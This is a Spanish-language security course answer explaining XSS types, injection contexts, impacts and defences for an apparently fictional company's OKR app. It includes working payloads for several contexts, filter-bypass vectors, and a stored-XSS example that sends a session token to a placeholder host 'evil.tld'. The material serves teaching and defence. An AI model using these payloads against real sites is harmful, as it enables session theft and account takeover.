# Módulo V — Objetivo 1: ¿Qué es XSS? (Tipos, contextos e impacto)

## Consigna

Investigá qué es una vulnerabilidad XSS (Cross-Site Scripting) y respondé en un documento:

1. Definí XSS con tus palabras. ¿Quién es la víctima real: el servidor o el usuario? ¿Por qué se dice que el navegador "confía" en el script inyectado?
2. Relacioná XSS con OWASP Top 10 A03:2021 (Injection) y CWE-79. ¿Por qué se lo considera una falla de inyección del lado del cliente?
3. Explicá la diferencia entre XSS Reflejado, Almacenado (Stored) y basado en DOM. Para cada uno: dónde se produce la inyección, si el payload pasa por el servidor, y un ejemplo en una aplicación de Bitsion.
4. Enumerá al menos 4 contextos de salida distintos donde puede terminar un dato no confiable (cuerpo HTML, atributo, JavaScript, URL, CSS) y mostrá un payload que funcione en cada uno.
5. Describí al menos 3 impactos reales de un XSS más allá de "mostrar un alert". ¿Por qué la flag HttpOnly de la cookie no elimina el riesgo?
6. ¿Por qué filtrar la etiqueta `<script>` con una lista negra no es una defensa válida? Dá dos ejemplos de payloads que no la usan.

---

## 1. Qué es XSS y quién es la víctima real

**XSS (Cross-Site Scripting)** es una vulnerabilidad en la que una aplicación web toma un dato controlado por un atacante y lo devuelve a un navegador **incrustado en la página sin tratarlo como dato**, de modo que el navegador lo interpreta y ejecuta como **código (HTML/JavaScript)** dentro del contexto del sitio. Dicho simple: la app deja que un string del atacante se convierta en script que corre en el navegador de otra persona.

**La víctima real es el usuario (su navegador), no el servidor.** El servidor normalmente no se ve comprometido: lo que se compromete es la **sesión del navegador de la víctima** y todo lo que ese navegador puede hacer en nombre de ella dentro del dominio. El atacante no ejecuta código en el servidor; ejecuta código en el cliente de otro usuario.

**¿Por qué se dice que el navegador "confía" en el script inyectado?** Porque el navegador aplica el modelo de seguridad del **mismo origen (Same-Origin Policy)**: todo el JavaScript que llega **servido desde `https://okr.bitsion.com`** se considera código legítimo de ese sitio y corre con **todos los privilegios de ese origen**. El navegador no distingue entre el script que escribió el equipo de Bitsion y el que inyectó el atacante: ambos vienen del mismo origen, así que ambos pueden leer el DOM, leer/usar cookies y `localStorage`, y hacer peticiones autenticadas a la API. El XSS **abusa de esa confianza del origen**: el código malicioso hereda la identidad y los permisos del sitio legítimo.

---

## 2. Relación con OWASP A03:2021 (Injection) y CWE-79

- **OWASP Top 10 A03:2021 – Injection:** XSS está incluido dentro de la categoría *Injection* (en ediciones previas tenía categoría propia; desde 2021 se fusionó aquí). El patrón es el mismo que SQLi o inyección de comandos: **datos no confiables se mezclan con código/estructura** y un intérprete los ejecuta.
- **CWE-79 – Improper Neutralization of Input During Web Page Generation:** es la debilidad concreta — la aplicación **no neutraliza (no codifica/sanitiza)** la entrada antes de incluirla en la página generada.

**¿Por qué es inyección "del lado del cliente"?** En SQLi el intérprete que se abusa es el **motor de base de datos** (en el servidor). En XSS el intérprete que se abusa es el **navegador de la víctima** (el motor de HTML/JavaScript), que vive en el cliente. La causa raíz es idéntica —no separar datos de código—, pero el **payload se ejecuta en el browser del usuario**, por eso se lo clasifica como inyección del lado del cliente.

---

## 3. XSS Reflejado, Almacenado y basado en DOM

| Tipo | Dónde se inyecta / persiste | ¿El payload pasa por el servidor? | Disparo |
|------|------------------------------|-----------------------------------|---------|
| **Reflejado** | En la **request** (query string, parámetro, formulario); el servidor lo "refleja" en la respuesta inmediata | **Sí**, va y vuelve por el servidor, pero no se guarda | La víctima debe abrir un **link preparado** por el atacante |
| **Almacenado (Stored)** | Se **persiste** en la base (comentario, descripción, nombre); se sirve después a quien vea ese contenido | **Sí**, y queda **guardado** | Se dispara solo cuando cualquier usuario carga la vista afectada |
| **Basado en DOM** | En el **cliente**: JS de la propia página toma una fuente controlable (ej. `location.hash`) y la escribe en el DOM | **No necesariamente** (el `#fragment` ni siquiera se envía al servidor) | La víctima abre un link; todo ocurre en el navegador |

### Ejemplos en una app de Bitsion (sistema de OKR, React + ASP.NET Core)

- **Reflejado —** buscador de objetivos. Endpoint `GET /api/objetivos?q=<término>`, y la UI muestra *"No se encontraron resultados para: {q}"* insertando `q` sin codificar. Un link como `https://okr.bitsion.com/buscar?q=<img src=x onerror=alert(document.domain)>` enviado a un gerente ejecuta el script cuando lo abre.

- **Almacenado —** descripción de un *Key Result*. Un empleado guarda como descripción de su KR el texto `<script>fetch('https://evil.tld/c?k='+localStorage.token)</script>`. Queda persistido en SQL Server. Cuando su **manager** abre el dashboard del equipo y se renderiza esa descripción sin escapar, el script corre en el navegador del manager. Es el más grave porque no requiere engañar a la víctima con un link: la víctima solo usa la app normalmente.

- **Basado en DOM —** navegación por pestañas. Un componente React lee `window.location.hash` para decidir qué panel mostrar y hace `panel.innerHTML = location.hash.slice(1)` (o un `dangerouslySetInnerHTML`). Con `https://okr.bitsion.com/tablero#<img src=x onerror=alert(1)>`, el `#...` **nunca llega al servidor**: el propio JavaScript del cliente toma la fuente insegura y la escribe en el DOM. La inyección es 100% client-side.

---

## 4. Contextos de salida y un payload para cada uno

El mismo dato es peligroso o inofensivo **según dónde caiga** en la página. Codificar "para HTML" no alcanza si el dato termina en un atributo JS o en una URL. Contextos típicos:

**1) Cuerpo HTML** (el dato cae entre tags, ej. `<div>DATO</div>`):
```html
<img src=x onerror=alert(document.domain)>
```
*(un `<script>alert(1)</script>` directo no se ejecuta si se inyecta vía `innerHTML`, por eso el `onerror` de una imagen rota es el clásico.)*

**2) Atributo HTML** (el dato cae dentro de un atributo, ej. `<input value="DATO">`): se rompe la comilla y se agrega un manejador de evento:
```
"><img src=x onerror=alert(1)>
```
o sin salir del atributo: `" autofocus onfocus="alert(1)`

**3) Contexto JavaScript** (el dato se interpola dentro de un `<script>`, ej. `var user = "DATO";`): se cierra el string y se inyecta código:
```
";alert(document.cookie);//
```
o si se puede cerrar el bloque: `</script><script>alert(1)</script>`

**4) Contexto URL** (el dato alimenta un `href`/`src`, ej. `<a href="DATO">`):
```
javascript:alert(document.domain)
```

**5) Contexto CSS** (el dato cae en un `style`/hoja de estilo). En navegadores modernos `expression()` ya no corre, pero el contexto sigue siendo peligroso para exfiltración y clickjacking; históricamente:
```css
background:url("javascript:alert(1)")
```
Hoy el riesgo CSS es más de **exfiltración de datos** (selectores + `url()` que filtran valores de atributos a un servidor atacante) y de defacement, más que ejecución directa.

> La conclusión del punto: **la codificación debe ser contextual.** El mismo valor necesita *HTML-encode*, *attribute-encode*, *JS-string-encode*, *URL-encode* o rechazo según el lugar exacto de salida.

---

## 5. Impactos reales (más allá del `alert`) y por qué HttpOnly no alcanza

Un `alert(1)` es solo la **prueba de concepto**. Como el script corre con la identidad del sitio y la sesión de la víctima, un XSS real permite, entre otros:

1. **Robo de sesión / secuestro de cuenta.** Si el token de sesión está en una cookie **sin** `HttpOnly` o en `localStorage`, el script lo lee (`document.cookie` / `localStorage`) y lo exfiltra a un servidor del atacante, que luego se hace pasar por la víctima.

2. **Acciones en nombre de la víctima (session riding).** Aunque no pueda *leer* el token, el navegador **adjunta la cookie automáticamente** en cada request al dominio. El script inyectado hace `fetch('/api/okr/transferir', {method:'POST', credentials:'include', ...})` y ejecuta operaciones con los permisos de la víctima: cambiar OKRs, aprobar algo, crear un usuario admin, etc. Es un CSRF "desde adentro" y se salta las defensas anti-CSRF porque corre en el propio origen.

3. **Keylogging y captura de credenciales/formularios.** El script engancha `addEventListener('keydown', ...)` o los `submit` de los formularios y roba lo que la víctima tipea (incluida su contraseña si vuelve a loguearse).

4. **Phishing dentro del dominio legítimo.** El script reescribe la página real y muestra un login falso **en `okr.bitsion.com`** con candado válido y URL correcta: la víctima no tiene cómo sospechar. Credenciales directas al atacante.

**¿Por qué `HttpOnly` NO elimina el riesgo?** La flag `HttpOnly` impide **una sola cosa**: que JavaScript lea el valor de la cookie (`document.cookie`). Cierra el vector del punto 1 (robo del string de sesión), y está muy bien ponerla. Pero **no impide nada de lo demás**: el XSS sigue pudiendo **usar** esa cookie haciendo peticiones autenticadas (el navegador la envía solo), leer y modificar el DOM, exfiltrar datos que estén en la página, hacer keylogging y montar phishing. `HttpOnly` protege el **valor** de la cookie, no la **sesión** ni el resto de la superficie. Es una mitigación de defensa en profundidad, no una solución al XSS.

---

## 6. Por qué una lista negra de `<script>` no es defensa (y dos payloads que no la usan)

Filtrar la cadena `<script>` (lista negra / blacklist) es inútil porque **la ejecución de JavaScript no depende de esa etiqueta**. Hay decenas de vectores alternativos: atributos de evento (`onerror`, `onload`, `onfocus`…), URIs `javascript:`, etiquetas que ejecutan solas, etc. Además las listas negras se evaden con **variaciones de mayúsculas, espacios, codificación HTML/URL, tags anidados o rotos** (`<scr<script>ipt>`), y siempre aparece un vector nuevo. Una lista negra intenta enumerar "lo malo", que es infinito; lo correcto es permitir solo "lo bueno".

Dos payloads que **no usan** `<script>` y ejecutan igual:

```html
<img src=x onerror=alert(document.domain)>
```
```html
<svg onload=alert(document.domain)>
```
(otros: `<body onpageshow=alert(1)>`, `<iframe src="javascript:alert(1)">`, `<a href="javascript:alert(1)">click</a>`, `<input autofocus onfocus=alert(1)>`.)

### La defensa correcta (lista blanca + codificación contextual + capas)

- **Codificación de salida según el contexto (output encoding):** escapar el dato en el momento de renderizarlo, con el encoder del contexto (HTML, atributo, JS, URL). Es la defensa principal.
- **Aprovechar el auto-escape del framework:** en la pila de Bitsion, **Razor** (ASP.NET Core) codifica por defecto con `@modelo`; **React** escapa automáticamente el texto en JSX; **Angular** sanitiza el binding `[innerHTML]`. El riesgo aparece cuando se **evita** esa protección: `dangerouslySetInnerHTML` en React, `bypassSecurityTrustHtml` en Angular, `@Html.Raw()` en Razor o `innerHTML` directo. Esos puntos son los que hay que auditar.
- **Sanitización con lista blanca** cuando se necesita permitir HTML (ej. un editor rich-text): usar **DOMPurify** y permitir solo tags/atributos seguros, nunca una blacklist propia.
- **Content Security Policy (CSP):** una cabecera que restringe de dónde se puede cargar/ejecutar script (idealmente sin `unsafe-inline`, con `nonce`/`hash`). Es **defensa en profundidad**: reduce el impacto aunque se cuele una inyección.
- **Cookies seguras:** `HttpOnly` + `Secure` + `SameSite` para la cookie de sesión (mitiga el robo del token, aunque —como vimos— no resuelve el XSS por sí sola).

> **Idea de fondo:** XSS es un problema de **separar datos de código** en la frontera de salida. No se arregla "buscando scripts malos" en la entrada, sino **codificando/sanitizando toda salida según su contexto** y sumando capas (CSP, cookies seguras) para limitar el daño.
